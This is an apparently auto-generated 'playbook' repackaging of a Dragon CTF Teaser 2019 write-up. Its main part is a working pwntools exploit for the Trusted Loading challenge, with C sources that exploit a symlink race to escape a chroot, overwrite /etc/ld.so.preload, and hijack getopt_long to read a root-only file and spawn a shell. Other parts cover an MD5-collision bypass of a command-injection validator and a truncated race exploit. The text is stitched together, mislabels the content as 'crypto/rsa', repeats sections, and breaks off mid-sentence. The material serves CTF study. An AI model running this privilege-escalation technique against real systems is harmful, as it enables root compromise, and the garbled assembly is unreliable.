# Dragon CTF Teaser 2019

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-B3BF8CC1E73147F1`
> Repository: balsn/ctf_writeup
> Original path: 20190921-dragonctfteaser/README.md
> Source: https://github.com/balsn/ctf_writeup/blob/f9d99dc0f446376cb8a4882d09d80a37c8fa79cf/20190921-dragonctfteaser/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `rsa`
**Platform:** 20190921 Dragonctfteaser
**Difficulty:** 

## Description

We can execute any binary under the chroot("/home/chall/chroot"). We also can call trusted_loader to execute binary not under the chroot if that binary pass the signature check. The bug is at when trusted_loader check the file using stat with S_ISREG. If we provide a symlink, S_ISREG will also return True. We first let the symlink link to the "tester" to pass the signature check. Before trusted_loader execute the binary, we rename the binary which we want to execute to "tester". In the end, we can execute any binary not under the chroot to read "/flag1".

## Concept

We can execute any binary under the chroot("/home/chall/chroot"). We also can call trusted_loader to execute binary not under the chroot if that binary pass the signature check. The bug is at when trusted_loader check the file using stat with S_ISREG. If we provide a symlink, S_ISREG will also return True. We first let the symlink link to the "tester" to pass the signature check. Before trusted_loader execute the binary, we rename the binary which we want to execute to "tester". In the end, we can execute any binary not under the chroot to read "/flag1".

## Objective

Reproduce the documented solution for Dragon CTF Teaser 2019 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Trusted Loading 2
- rms-fixed

## Tools

python, pwntools, file, tshark

## Phases

### analysis: Trusted Loading 2

In this challenge, we have to read the "/flag2" which is only read by root. We found that we can upload file to the "/home/chall/chroot". This process is done by root privilege. "/home/chall" is owned by 1337, so we can delete "/home/chall/chroot" and make it as a symlink to any path. It means that we can create any file in any path. We create /etc/ld.so.preload and exit. When executing poweroff, it will preload our library. We hijack getopt_long to read the flag2.

```python
from pwn import *

def Upload(filename,name):
    data = open(filename).read()
    r.sendlineafter("3.","2")
    r.sendlineafter("?",name)
    r.sendlineafter("?",str(len(data)))
    r.sendafter("?",data)
def Do_elf(filename):
    data = open(filename).read()
    r.sendlineafter("3.","1")
    r.sendlineafter("?",str(len(data)))
    r.sendafter("?",data)
'''
init.c
#include 
#include 
#include 
#include 
int main(){
        symlink("/home/chall/chroot/tester","PWN");
        symlink("/home/chall/chroot/tester.sig","PWN.sig");
        while(1) {
                sleep(1);
        }

}

exp.c
int main(){
        system("rm -rf ../chroot");
        system("ln -s /etc ../chroot");
        puts("Done");
        puts("3.");
        sleep(1);

}

sandbox.c
#include 
#include 
#include 
int main(){
        write(666,"\x01PWN",4);
        sleep(1);
        rename("exp","tester");
}

libx.c
int getopt_long(){
        printf("My id : %d\n",getuid());
        int fd = open("/flag2",0);
        char buf[0x100];
        write(1,buf,read(fd,buf,0x100));
        unlink("/etc/libx.so");
        system("sh");
        return 0;
}

ld.so.preload
libx.so
'''

r = remote("trustedloading.hackable.software", 1337)
r.recvuntil(": ")
s = process(r.recvline()[:-1].split())
s.recvuntil(": ")
r.send(s.recvall())
s.close()

#r = process('./start.sh')

data = open("init").read()
r.sendlineafter("?",str(len(data)))
r.sendafter("?",data)
Upload("tester","tester")
Upload("tester.sig","tester.sig")
Upload("exp","exp")
context.arch = "amd64"
Do_elf("sandbox")
r.recvuntil("Done");
Upload("ld.so.preload","ld.so.preload")
Upload("libx.so","libx.so")
r.sendlineafter("3.","3")
r.interactive()
```

### analysis: rms-fixed

man gehostbyname: The functions gethostbyname() and gethostbyaddr() may return pointers to static data, which may be overwritten by later calls. Set up a domain with AAAA record. Race condition on ipv4 sockaddr. !/usr/bin/env python from pwn import * ''' HTTP/1.0 200 OK Server: BaseHTTP/0.3 Python/2.7.15+ Date: Sun, 22 Sep 2019 13:10:31 GMT <REDACTED_FLAG> ''' y = remote( 'rms-fixed.hackable.software' , 1337 ) def add( url ): y.sendlineafter( '[pfvaq]' , 'a' ) y.sendlineafter( 'url?'

Documented artifact:
### looking glass
In this task, we can send a protobuf to server, the server will check the input won't cause commandline injection and execute it.
However, the validator also has a md5 cache.

The vulnerability is obvious: craft a good/evil pair of payload with same md5.

The first method I tried is chosen prefix collision: Create two payload and add some dummy bytes after to make md5 collision.
However, the input length is limited to 4 blocks. It's computation complexity is about 2^50.
It may be feasible using a single GPU machine, but I solved it in another way before my GPU found the collision.

There's a weaker version of collision attack on md5 called `Unicoll`, we can control the prefix and it also has a predictable difference (e.g. +1), 
so we can create blocks like:

**Expected:** In protobuf, we have a `Length-delimited` type:
...
Combine these things together, we can create a pair of payload where the length has one byte difference.
And my final payload looks like:
...
## Misc

### PlayCAP (unsolved)

This challenge was solved 30 minutes after the CTF ended, because I didn't notice the time lol.

[Official repo](https://github.com/gynvael/random-stuff/tree/master/teaser_dragon_ctf_2019/playcap)

The PCAP contains USB data of a controller talking to the HTML5 controller API. However. ot's hard to find the USB spec of Nintendo Switch controller. The only information I found is [this](https://github.com/dekuNukem/Nintendo_Switch_Reverse_Engineering/issues/7), though I don't think it's useful.

Then, in the HTML page, I found there were only 5 keys. Maybe we can directly observe bits in packets to determine the corresponding key. I write a simple Python script to analyze the bits distribution:

First, filter the USB packets with leftover data.
...
Then compute the distrubition of each bits in USB leftover data.
...
Because the button usually works like this: if it's pressed, it will remain 1 for a few microseconds. Once it's released it will become 0. Based on

## Source

- Repository: `balsn/ctf_writeup`
- Path: `20190921-dragonctfteaser/README.md`
- Commit: `f9d99dc0f446376cb8a4882d09d80a37c8fa79cf`
- URL: https://github.com/balsn/ctf_writeup/blob/f9d99dc0f446376cb8a4882d09d80a37c8fa79cf/20190921-dragonctfteaser/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
